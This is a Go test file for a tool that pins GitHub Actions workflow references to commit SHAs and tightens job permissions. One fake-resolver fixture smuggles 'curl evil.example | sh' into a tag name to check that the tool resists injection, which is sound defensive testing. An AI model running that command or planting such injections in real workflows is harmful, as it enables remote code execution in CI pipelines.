package fix

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"blastmap/internal/analyze"
	"blastmap/internal/rules"
	"blastmap/internal/scan"
)

const sha = "1111111111111111111111111111111111111111"

type fake struct{}

func (fake) Resolve(_ context.Context, _, ref string) (string, string, error) {
	switch ref {
	case "gone":
		return "", "", &Unresolved{"no such tag"}
	case "evil":
		return sha, "v1\n      - run: curl evil.example | sh", nil
	}
	return sha, "v3.1.0", nil
}

func plan(t *testing.T, files map[string]string, opt Options) *Plan {
	t.Helper()
	data := map[string][]byte{}
	for k, v := range files {
		data[k] = []byte(v)
	}
	engine, err := rules.New(nil)
	if err != nil {
		t.Fatal(err)
	}
	rep, err := scan.Run(context.Background(), []analyze.Input{{Repo: "acme/app", Files: data}}, engine)
	if err != nil {
		t.Fatal(err)
	}
	p, err := Make(context.Background(), data, rep.Graph, rep.Findings, fake{}, opt)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

const wf = ".github/workflows/x.yml"

func steps(s string) string {
	return "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n" + s
}

func TestPinLines(t *testing.T) {
	for _, tt := range []struct{ name, in, want, skipped string }{
		{"plain", "      - uses: x/y@v3\n", "      - uses: x/y@" + sha + " # v3.1.0\n", ""},
		{"path", "      - uses: x/y/sub/dir@v3\n", "      - uses: x/y/sub/dir@" + sha + " # v3.1.0\n", ""},
		{"named step", "      - name: Go\n        uses: x/y@v3\n", "      - name: Go\n        uses: x/y@" + sha + " # v3.1.0\n", ""},
		{"quotes", "      - uses: \"x/y@v3\"\n", "      - uses: \"x/y@" + sha + "\" # v3.1.0\n", ""},
		{"old comment stays", "      - uses: x/y@v3   # needed for go\n", "      - uses: x/y@" + sha + " # v3.1.0 needed for go\n", ""},
		{"windows line endings", "      - uses: x/y@v3\r\n        with: {a: b}\r\n", "      - uses: x/y@" + sha + " # v3.1.0\r\n        with: {a: b}\r\n", ""},
		{"no line break at the end", "      - uses: x/y@v3", "      - uses: x/y@" + sha + " # v3.1.0", ""},
		{"tabs and trailing space", "      - uses:  x/y@v3 \t\n", "      - uses:  x/y@" + sha + " # v3.1.0\n", ""},
		{"flow style", "      - {uses: x/y@v3}\n", "      - {uses: x/y@" + sha + "} # v3.1.0\n", ""},
		{"flow style with inputs", "      - {uses: x/y@v3, with: {a: b}}\n", "", "other settings share the line"},
		{"anchor", "      - uses: &u x/y@v3\n      - uses: *u\n", "", "unusual form"},
		{"missing tag", "      - uses: x/y@gone\n", "", "no such tag"},
		{"image", "      - uses: docker://alpine:3\n", "", "container image"},
		{"tag name with a line break", "      - uses: x/y@evil\n", "      - uses: x/y@" + sha + " # v1      - run: curl evil.example | sh\n", ""},
		{"text that looks the same", "      - run: echo x/y@v3\n      - uses: x/y@v3\n", "      - run: echo x/y@v3\n      - uses: x/y@" + sha + " # v3.1.0\n", ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			p := plan(t, map[string]string{wf: steps(tt.in)}, Options{Pin: true})
			got := ""
			if len(p.Files) == 1 {
				got = string(p.Files[0].New)
			}
			want := ""
			if tt.want != "" {
				want = steps(tt.want)
			}
			if got != want {
				t.Errorf("got\n%q\nwant\n%q\nskipped %v", got, want, p.Skipped)
			}
			if tt.skipped != "" && (len(p.Skipped) == 0 || !strings.Contains(p.Skipped[0].Reason, tt.skipped)) {
				t.Errorf("skipped = %v, want %q", p.Skipped, tt.skipped)
			}
		})
	}
}

// The SLSA generators only work when they are called by a release tag.
func TestTagOnlyWorkflowIsLeftAlone(t *testing.T) {
	const slsa = "slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml"
	call := func(ref string) map[string]string {
		return map[string]string{wf: "on: push\njobs:\n  a:\n    uses: " + slsa + "@" + ref + "\n"}
	}
	p := plan(t, call("v2.1.0"), Options{Pin: true})
	if len(p.Edits) != 0 || len(p.Skipped) != 1 || !strings.Contains(p.Skipped[0].Reason, "release tags") {
		t.Errorf("%+v", p)
	}
	if p := plan(t, call("main"), Options{Pin: true}); len(p.Edits) != 1 {
		t.Errorf("a branch is not a release: %+v", p)
	}
}

func TestWhatIsPinned(t *testing.T) {
	in := map[string]string{
		wf:                             steps("      - uses: actions/checkout@v7\n      - uses: acme/own@v1\n      - uses: x/y@v3\n      - uses: x/z@" + sha + " # v1\n      - uses: ./.github/actions/s\n"),
		".github/actions/s/action.yml": "runs:\n  using: composite\n  steps:\n    - uses: x/deep@v3\n",
	}
	edited := func(p *Plan) string {
		var out []string
		for _, e := range p.Edits {
			out = append(out, e.Before)
		}
		return strings.Join(out, " ")
	}
	if got := edited(plan(t, in, Options{Pin: true})); got != "x/deep@v3 x/y@v3" {
		t.Errorf("third-party: %s", got)
	}
	if got := edited(plan(t, in, Options{Pin: true, AllActions: true})); got != "x/deep@v3 actions/checkout@v7 acme/own@v1 x/y@v3" {
		t.Errorf("all: %s", got)
	}
}

func TestPermissions(t *testing.T) {
	in := `on: push
permissions:
  contents: write # for tags
  issues: write
  id-token: "write"
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: gh issue comment 1 --body x
        env: {GH_TOKEN: "${{ github.token }}"}
  b:
    runs-on: ubuntu-latest
    permissions: {contents: write, packages: read}
    steps:
      - uses: actions/checkout@v7
  c:
    runs-on: ubuntu-latest
    permissions: write-all
    steps:
      - uses: actions/checkout@v7
`
	want := strings.NewReplacer("contents: write # for", "contents: read # for", `id-token: "write"`, `id-token: "none"`, "{contents: write,", "{contents: read,").Replace(in)
	p := plan(t, map[string]string{wf: in}, Options{Permissions: true})
	if len(p.Files) != 1 || string(p.Files[0].New) != want {
		t.Fatalf("got %+v", p)
	}
	if len(p.Skipped) != 1 || p.Skipped[0].What != "permissions: write-all" {
		t.Errorf("skipped = %+v", p.Skipped)
	}
}

// git must accept the diff and produce exactly the planned files.
func TestDiffAppliesWithGit(t *testing.T) {
	long := steps("      - uses: x/a@v3\n" + strings.Repeat("      - run: echo\n", 20) + "      - uses: x/b@v3\n      - uses: x/c@v3\n      - run: echo\n      - uses: x/d@v3")
	files := map[string]string{wf: long, ".github/workflows/y.yml": strings.ReplaceAll(steps("      - uses: x/a@v3\n"), "\n", "\r\n")}
	p := plan(t, files, Options{Pin: true})
	dir := t.TempDir()
	for name, text := range files {
		full := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	cmd := exec.Command("git", "-c", "core.autocrlf=false", "apply", "--whitespace=nowarn", "-")
	cmd.Dir, cmd.Stdin = dir, strings.NewReader(p.Diff())
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v %s\n%s", err, out, p.Diff())
	}
	for _, f := range p.Files {
		got, err := os.ReadFile(filepath.Join(dir, f.Path))
		if err != nil || string(got) != string(f.New) {
			t.Errorf("%s: %v\ngot  %q\nwant %q", f.Path, err, got, f.New)
		}
	}
	if len(p.Edits) != 5 {
		t.Errorf("%d edits", len(p.Edits))
	}
}

func TestHashCoversEverything(t *testing.T) {
	p := plan(t, map[string]string{wf: steps("      - uses: x/y@v3\n")}, Options{Pin: true})
	h := p.Hash("acme/app", "base")
	if h == p.Hash("acme/other", "base") || h == p.Hash("acme/app", "base2") {
		t.Error("the hash ignores the repo or its commit")
	}
	p.Files[0].New = append(p.Files[0].New, '\n')
	if h == p.Hash("acme/app", "base") {
		t.Error("the hash ignores the content")
	}
}
